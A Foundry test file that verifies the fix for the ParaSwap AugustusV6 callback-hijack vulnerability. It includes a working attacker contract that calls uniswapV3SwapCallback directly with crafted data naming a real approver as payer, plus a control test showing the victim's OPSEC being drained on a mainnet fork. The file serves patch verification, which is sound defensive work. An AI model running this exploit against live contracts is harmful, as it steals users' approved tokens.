// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the ParaSwap AugustusV6 callback hijack (March 2024).
//
// The fix (patch/fix.diff): uniswapV3SwapCallback() checks that msg.sender is the
// canonical UniswapV3 pool for the (token0, token1, fee) in `data` BEFORE it branches.
// In the original AugustusV6 that check only ran in the single-pool `else` branch; the
// multi-hop branch (data.length > 160) skipped it, read the payer from `data` and started
// a real pool swap that the victim paid for. This is the change ParaSwap shipped in
// AugustusV6.1 (0x000dB803A70511E09dA650D4C0506d0000100000).
//
// AugustusV6 has no source view in the Playground bundle (Etherscan flags it as a proxy),
// so this is a forge-only patch. patch/runtime/<address>.hex is the patched verified
// source (patch/src/src/util/UniswapV3Utils.sol + the other 46 verified files) compiled
// with the settings that reproduce the on-chain bytecode exactly (solc 0.8.22, viaIR,
// optimizer 1,000,000 runs, evm shanghai, no CBOR metadata), immutables carried over.
//
// Run offline: _shared/run_poc.sh 2024-03-Paraswap_exp --match-path test/Paraswap_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
}

struct UniswapV3Data {
    address srcToken;
    address destToken;
    uint256 fromAmount;
    uint256 quotedAmount;
    uint256 toAmount;
    bytes32 metadata;
    address payable beneficiary;
    bytes pools;
}

interface IAugustusV6 {
    function uniswapV3SwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata data) external;
    function swapExactAmountInOnUniswapV3(UniswapV3Data calldata uniData, uint256 partnerAndFee, bytes calldata permit)
        external
        payable
        returns (uint256 receivedAmount, uint256 paraswapShare, uint256 partnerShare);
    function swapExactAmountOutOnUniswapV3(UniswapV3Data calldata uniData, uint256 partnerAndFee, bytes calldata permit)
        external
        payable
        returns (uint256 spentAmount, uint256 receivedAmount, uint256 paraswapShare, uint256 partnerShare);
}

address constant AUGUSTUS_V6 = 0x00000000FdAC7708D0D360BDDc1bc7d097F47439;
address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
address constant OPSEC = 0x6A7eFF1e2c355AD6eb91BEbB5ded49257F3FED98;
address constant WTAO = 0x77E06c9eCCf2E797fd462A92B6D7642EF85b0A44;
address constant OPSEC_WETH_POOL = 0x45f4d60405b797a2b0e5eA581fe6EA445CB46b8f; // UniswapV3 OPSEC/WETH 1%
// User with a standing OPSEC approval to AugustusV6 (the PoC's `from`).
address constant VICTIM = 0x0cc396F558aAE5200bb0aBB23225aCcafCA31E27;
// One pool in the router's encoding: direction bit | token0, token1, fee. Direction 1 = zeroForOne (pay OPSEC).
bytes32 constant OPSEC_WITH_DIRECTION = 0x8000000000000000000000006a7eff1e2c355ad6eb91bebb5ded49257f3fed98;

/// The attack from test/Paraswap_exp.sol (ContractTest.testExploit), moved into its own
/// contract so it can run against both versions: call the callback directly with 256 bytes
/// of `data` (recipient, payer = victim, a decoy pool, then the real OPSEC/WETH pool).
contract ParaswapAttacker {
    function run() external {
        bytes memory data = abi.encode(
            address(this), VICTIM, WTAO, WETH, uint256(3000), OPSEC_WITH_DIRECTION, WETH, uint256(10_000)
        );
        IAugustusV6(AUGUSTUS_V6).uniswapV3SwapCallback(0, 10e18, data);
    }
}

contract ParaswapPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x00000000fdac7708d0d360bddc1bc7d097f47439.hex";
    uint256 constant VICTIM_OPSEC = 37_415_569_780_101_599_881_831; // at the fork block
    uint256 constant VICTIM_ALLOWANCE = 24_000 ether;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 19_470_560);
        vm.label(AUGUSTUS_V6, "AugustusV6");
        vm.label(WETH, "WETH");
        vm.label(OPSEC, "OPSEC");
        vm.label(WTAO, "wTAO");
        vm.label(OPSEC_WETH_POOL, "OPSEC/WETH pool");
        vm.label(VICTIM, "Victim (OPSEC approver)");
    }

    function _applyPatch() internal {
        vm.etch(AUGUSTUS_V6, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (ParaswapAttacker) {
        return new ParaswapAttacker{salt: bytes32(uint256(0xbad))}();
    }

    function _pool() internal pure returns (bytes memory) {
        return abi.encode(OPSEC_WITH_DIRECTION, WETH, uint256(10_000));
    }

    /// Control: on the original AugustusV6 the attacker gets 10 WETH paid for with the victim's OPSEC.
    function test_vulnerable_callbackDrainsApprover() public {
        assertEq(IERC20Min(OPSEC).balanceOf(VICTIM), VICTIM_OPSEC);
        assertEq(IERC20Min(OPSEC).allowance(VICTIM, AUGUSTUS_V6), VICTIM_ALLOWANCE);

        ParaswapAttacker attacker = _newAttacker();
        attacker.run();

        uint256 taken = VICTIM_OPSEC - IERC20Min(OPSEC).balanceOf(VICTIM);
        emit log_named_decimal_uint("vulnerable: attacker WETH", IERC20Min(WETH).balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: victim OPSEC taken", taken, 18);
        assertEq(IERC20Min(WETH).balanceOf(address(attacker)), 10 ether, "attacker receives 10 WETH");
        assertGt(taken, 21_000 ether, "victim pays ~21,382 OPSEC");
        assertEq(IERC20Min(OPSEC).allowance(VICTIM, AUGUSTUS_V6), VICTIM_ALLOWANCE - taken);
    }

    /// Patched: the same direct callback reverts with InvalidCaller(); the victim keeps every OPSEC.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        ParaswapAttacker attacker = _newAttacker();
        uint256 poolWethBefore = IERC20Min(WETH).balanceOf(OPSEC_WETH_POOL);

        vm.expectRevert(bytes4(0x48f5c3ed)); // InvalidCaller()
        attacker.run();

        emit log_named_decimal_uint("patched: attacker WETH", IERC20Min(WETH).balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: victim OPSEC", IERC20Min(OPSEC).balanceOf(VICTIM), 18);
        assertEq(IERC20Min(WETH).balanceOf(address(attacker)), 0, "attacker gets nothing");
        assertEq(IERC20Min(OPSEC).balanceOf(VICTIM), VICTIM_OPSEC, "victim keeps all OPSEC");
        assertEq(IERC20Min(OPSEC).allowance(VICTIM, AUGUSTUS_V6), VICTIM_ALLOWANCE, "allowance untouched");
        assertEq(IERC20Min(WETH).balanceOf(OPSEC_WETH_POOL), poolWethBefore, "pool untouched");
    }

    /// Patched: an honest exact-out swap still works. The genuine pool calls the callback,
    /// passes the check, and the router pulls the caller's own OPSEC.
    function test_patched_exactOutSwapStillWorks() public {
        _applyPatch();
        uint256 opsecBefore = IERC20Min(OPSEC).balanceOf(VICTIM);
        uint256 wethBefore = IERC20Min(WETH).balanceOf(VICTIM);

        UniswapV3Data memory d = UniswapV3Data({
            srcToken: OPSEC,
            destToken: WETH,
            fromAmount: 5000 ether, // max OPSEC in
            quotedAmount: 0, // no positive-slippage fee
            toAmount: 1 ether, // exactly 1 WETH out
            metadata: bytes32(0),
            beneficiary: payable(VICTIM),
            pools: _pool()
        });
        vm.prank(VICTIM);
        (uint256 spent, uint256 received,,) = IAugustusV6(AUGUSTUS_V6).swapExactAmountOutOnUniswapV3(d, 0, "");

        uint256 wethGot = IERC20Min(WETH).balanceOf(VICTIM) - wethBefore;
        uint256 opsecPaid = opsecBefore - IERC20Min(OPSEC).balanceOf(VICTIM);
        emit log_named_decimal_uint("exact-out: WETH received", wethGot, 18);
        emit log_named_decimal_uint("exact-out: OPSEC paid", opsecPaid, 18);
        assertEq(received, 1 ether);
        assertGe(wethGot, 1 ether - 1, "user gets the 1 WETH it asked for");
        assertEq(opsecPaid, spent, "user pays exactly what the pool charged");
        assertGt(opsecPaid, 0);
        assertLt(opsecPaid, 5000 ether);
    }

    /// Patched: an honest exact-in swap still works through the same callback.
    function test_patched_exactInSwapStillWorks() public {
        _applyPatch();
        uint256 opsecBefore = IERC20Min(OPSEC).balanceOf(VICTIM);
        uint256 wethBefore = IERC20Min(WETH).balanceOf(VICTIM);

        UniswapV3Data memory d = UniswapV3Data({
            srcToken: OPSEC,
            destToken: WETH,
            fromAmount: 1000 ether, // exactly 1,000 OPSEC in
            quotedAmount: type(uint128).max, // no positive-slippage fee
            toAmount: 1, // min WETH out
            metadata: bytes32(0),
            beneficiary: payable(VICTIM),
            pools: _pool()
        });
        vm.prank(VICTIM);
        (uint256 received,,) = IAugustusV6(AUGUSTUS_V6).swapExactAmountInOnUniswapV3(d, 0, "");

        uint256 wethGot = IERC20Min(WETH).balanceOf(VICTIM) - wethBefore;
        emit log_named_decimal_uint("exact-in: WETH received", wethGot, 18);
        assertEq(opsecBefore - IERC20Min(OPSEC).balanceOf(VICTIM), 1000 ether, "user pays exactly 1,000 OPSEC");
        assertGt(wethGot, 0, "user receives WETH");
        assertGe(wethGot + 1, received);
    }

    /// Patched: the callback still rejects a caller that is not the pool `data` names, even
    /// with the single-pool layout (unchanged behaviour of the original check).
    function test_patched_singlePoolCallbackStillChecked() public {
        _applyPatch();
        bytes memory data = abi.encode(address(this), VICTIM, OPSEC_WITH_DIRECTION, WETH, uint256(10_000));
        vm.expectRevert(bytes4(0x48f5c3ed)); // InvalidCaller()
        IAugustusV6(AUGUSTUS_V6).uniswapV3SwapCallback(1000 ether, 0, data);
        assertEq(IERC20Min(OPSEC).balanceOf(VICTIM), VICTIM_OPSEC);
    }
}
